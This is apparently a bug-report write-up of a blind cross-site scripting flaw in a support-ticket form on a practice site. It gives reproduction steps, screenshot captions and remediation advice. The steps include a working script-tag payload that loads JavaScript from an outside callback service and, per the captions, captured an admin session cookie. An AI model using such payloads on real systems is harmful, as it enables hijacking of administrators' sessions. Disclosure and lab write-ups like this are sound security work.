## Title
Blind XSS - SupportHub Customer Support
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://supporthub.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the support request submission flow. A submitted payload executes when the request is displayed in the admin workspace and sends a callback to an XSS reporting service.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit https://supporthub.pwnedbox.site/ and click **Send a request**.
2. Enter the following payload in the **Subject** and **Message** fields:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Fill in the name and email, select a category and priority, and click **Submit request**.
4. Sign in to the admin panel and view the support requests page.
5. Check the XSS reporting dashboard for a callback from the admin page.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. SupportHub homepage with the **Send a request** option.

<img width="1920" height="970" alt="1" src="https://github.com/user-attachments/assets/350a91dd-a7c1-43b6-bced-81f7112c51c6" />

2. Support request form containing the payload in the subject and message fields.

<img width="1920" height="969" alt="2" src="https://github.com/user-attachments/assets/9ddbd619-121e-4ce1-a3a3-f9cb445846b2" />

3. Confirmation that the support request was submitted.

<img width="1920" height="967" alt="3" src="https://github.com/user-attachments/assets/f93af1a5-a5ce-4972-a6c2-331d8a537ae6" />

4. Request status page displaying the submitted ticket.

<img width="1920" height="967" alt="4" src="https://github.com/user-attachments/assets/308c7a0f-2a30-4818-b192-11fc55ba4427" />

5. Admin sign-in page.

<img width="1920" height="967" alt="5" src="https://github.com/user-attachments/assets/645144e0-dd94-4136-998a-1e416afb3575" />

6. Submitted ticket displayed in the admin workspace.

<img width="1920" height="969" alt="6" src="https://github.com/user-attachments/assets/0a77e438-6d86-49eb-8306-055f6b12dbe2" />

7. XSS reporting dashboard showing a callback from the admin page.

<img width="1920" height="971" alt="7" src="https://github.com/user-attachments/assets/c2074006-8f3d-4bd3-8518-3a7b7606e378" />

8. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="969" alt="8" src="https://github.com/user-attachments/assets/6abb3966-7b4f-4229-b62b-fdb5dc979161" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can submit a support request containing JavaScript that executes in an administrator’s browser. The script can access JavaScript-readable cookies, including the captured session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to support request fields displayed in the admin panel.
2. Render user-supplied content as text rather than HTML.
3. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
4. Implement a restrictive Content Security Policy as an additional layer of protection.
